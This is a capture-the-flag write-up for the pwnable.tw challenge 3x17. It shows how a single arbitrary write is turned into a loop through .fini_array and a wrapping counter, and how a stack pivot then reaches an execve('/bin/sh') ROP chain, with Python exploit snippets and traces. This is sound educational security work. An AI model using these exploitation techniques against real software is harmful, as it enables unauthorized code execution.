+++
authors = ["Shengtuo Hu"]
title = "3x17"
description = "A pwnable.tw writeup: one 24-byte write, a one-byte counter that wraps around, a loop in .fini_array, and two ways to pivot the stack into a ROP chain, each with a step-by-step memory trace."
date = 2027-01-01T21:45:00-08:00
[taxonomies]
tags = ["pwnable.tw", "Reverse Engineering"]
[extra]
toc = false
+++

- 3x17 (150 pts): <https://pwnable.tw/challenge/#32>
- My exploit: <https://github.com/h1994st/pwnable/blob/main/pwnable.tw/3x17/exploit.py>

`3x17` gives us one write to any address, and then it exits. In this writeup, we use this write to turn the exit into a loop, which gives us as many writes as we need. Then, we put a ROP chain in `.fini_array`, and move the stack there. The last step has two variants, and I show both of them.

## Overview

The challenge gives us a 64-bit binary. It is statically linked, so there is no libc file.

| Protection | Status  | What it means here                                |
| ---------- | ------- | ------------------------------------------------- |
| RELRO      | Partial | `.fini_array` is writable                         |
| Canary     | Yes     | not a problem, `main` always passes its own check |
| NX         | Yes     | no shellcode, so we need a ROP chain              |
| PIE        | No      | all the code and data are at fixed addresses      |

The binary is stripped, so the function names below are mine. `main` is short:

```c,name=main (decompiled)
unsigned char counter;  // 0x4b9330

char buf[0x18];
counter++;
if (counter == 1) {
  write(1, "addr:", 5);
  read(0, buf, 0x18);
  addr = (char *)atoi(buf);
  write(1, "data:", 5);
  read(0, addr, 0x18);  // write to any address
}
return 0;
```

The address is a decimal number, and we can write up to 24 bytes there.

## The Bug

The write itself is given to us. The problem is that we have only one. `counter` is there to make sure of this: if `main` runs again, the counter is 2, and `main` does nothing.

However, `counter` has only one byte. After 255, it goes back to 0, and then to 1. So, if we call `main` 256 more times, we get another write.

## The Target

What runs after `main`? When `main` returns, the program calls `exit`, and `exit` calls `__libc_csu_fini`. This function calls every entry of `.fini_array`, from the last one to the first one:

```c,name=__libc_csu_fini (decompiled)
void (*fini_array[2])(void);  // 0x4b40f0

for (i = 1; i >= 0; i--)
  fini_array[i]();
_fini();
```

There are two entries, and I call them slot 0 and slot 1. Our 24 bytes are enough to overwrite both:

| Slot | Address    | New value         | Called |
| ---- | ---------- | ----------------- | ------ |
| 1    | `0x4b40f8` | `main`            | first  |
| 0    | `0x4b40f0` | `__libc_csu_fini` | second |

Now, `__libc_csu_fini` calls `main`, and then calls itself. This is an endless loop, and each round adds 1 to `counter`. Every 256 rounds, `main` asks for an address again.

## Step by Step

Before going through the exploit, here is the whole process with a bare `ret` in slot 1, the first of the two variants. The other variant has its own trace in "Variant 2: main". Every value comes from one run of each variant. Use the buttons, or the arrow keys after clicking one of them.

{{<trace src="trace.json" label="9ch" value="12ch" caption="The two slots of .fini_array, the 80 bytes after them, and the counter, one qword per row. The addresses are the same on the remote server, because there is no PIE." />}}

## Looping main

The first write sets both slots:

```python
def write(addr, data):
    io.sendafter(b"addr:", str(addr).encode())
    io.sendafter(b"data:", data)


fini_array = 0x4B40F0
csu_fini = 0x402960
main = 0x401B6D

write(fini_array, p64(csu_fini) + p64(main))
```

After that, we do not need to do anything for the other 255 rounds. They do not read any input, so the next `addr:` appears almost immediately.

Note that, this loop is a recursion: `__libc_csu_fini` never returns. Each round uses `0x20` bytes of the stack. The whole exploit needs 1,536 rounds, which is only 48 KB, so we do not run out of stack.

## The ROP Chain

The goal is `execve("/bin/sh", NULL, NULL)`. A static binary contains a lot of code, so all the gadgets are there. We put the chain directly after the two slots, and use one write for each pair:

```python
bin_sh = fini_array + 11 * 8

write(fini_array + 2 * 8, p64(pop_rax) + p64(0x3B))
write(fini_array + 4 * 8, p64(pop_rdi) + p64(bin_sh))
write(fini_array + 6 * 8, p64(pop_rsi) + p64(0))
write(fini_array + 8 * 8, p64(pop_rdx) + p64(0))
write(fini_array + 10 * 8, p64(syscall) + b"/bin/sh\x00")
```

The string is also in the chain, in the last qword. This area is the beginning of `.data.rel.ro`. The program does not use the old values again before we get a shell.

> [!NOTE]
> The program headers mark `.fini_array` and `.data.rel.ro` as RELRO, which means "read-only after startup". However, this binary never calls `mprotect` to apply it, so both are still writable.

We must not touch the two slots yet, because they keep the loop running.

## Moving the Stack

The chain is ready, but `rsp` still points to the real stack. Here, `__libc_csu_fini` helps us. It keeps the address of `.fini_array` in `rbp`:

```asm,name=__libc_csu_fini
lea  rbp, [rip+0xb1781]   ; 0x4b40f0
...
call qword ptr [rbp+rbx*8]
```

So, when it calls slot 0, `rbp` is `0x4b40f0`, and we do not need to leak anything. If slot 0 is `leave; ret`, this happens:

1. `leave` copies `rbp` to `rsp`, and then pops slot 0 into `rbp`. Now, `rsp` is `0x4b40f8`.
2. `ret` pops slot 1 and jumps there. Now, `rsp` is `0x4b4100`, the beginning of our chain.

`rsp` is already correct, but the program now runs slot 1, not the chain. So, slot 1 has to be some code that returns with the same `rsp`. There are two simple choices:

| Variant | Slot 1 | Last write | Calls of `main` |
| ------- | ------ | ---------- | --------------- |
| 1       | `ret`  | 16 bytes   | 1,537           |
| 2       | `main` | 8 bytes    | 1,538           |

### Variant 1: ret

My exploit uses this one. The last write replaces both slots:

```python
write(fini_array, p64(leave_ret) + p64(ret))
```

The bare `ret` pops the next qword, which is `pop rax; ret`, and the chain starts.

Is it safe to overwrite slot 1, when the loop needs it? Yes, because of the order. This write happens inside `main`, so slot 1 was already called in this round. The next call is slot 0, and it never comes back.

### Variant 2: main

Slot 1 is already `main`, so we can also leave it there, and only write slot 0:

```python
write(fini_array, p64(leave_ret))
```

`leave; ret` now jumps to `main`, for the last time. The counter was 1 in the last write, so it is 2 now, and `main` skips its body. It only runs the beginning and the end of the function, and any normal function returns with `rsp` just after the return address. Here, this is `0x4b4100` again. The `ret` of `main` does the same job as the bare `ret` in variant 1.

{{<trace src="trace-main.json" label="9ch" value="12ch" caption="Slot 1 = main, after the chain is ready: .fini_array, the chain and the counter. The canary is random, so it is different in each run." />}}

There is one interesting detail. `rsp` is in `.fini_array` at this point, so `main` creates its stack frame there:

- `push rbp` overwrites slot 1.
- The canary overwrites slot 0.

This is fine, because we do not need the slots anymore. The frame grows down, and our chain is above it, so the chain does not change. The canary check also passes, because `main` writes the canary and checks it in the same call.

Both variants get a shell. I prefer the first one, because it does not depend on what `main` does. The second one needs no extra gadget, and its last write is shorter.

## References

- [0xfeebe's writeup of 3x17](https://0xfeebe.medium.com/3x17-pwnable-tw-7713f7d41ffa)
- [xuanxuanblingbling's writeup of 3x17](https://xuanxuanblingbling.github.io/ctf/pwn/2019/09/06/317/)
